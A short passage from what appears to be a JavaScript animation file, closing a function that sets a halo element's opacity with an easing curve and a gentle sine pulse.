        E.setOp(clHalo, E.P(lt, bStart + 0.15, 1.1, E.easeOutQuint) * (0.88 + 0.12 * Math.sin(mt * 2.1)));
      };
    },
  },
};
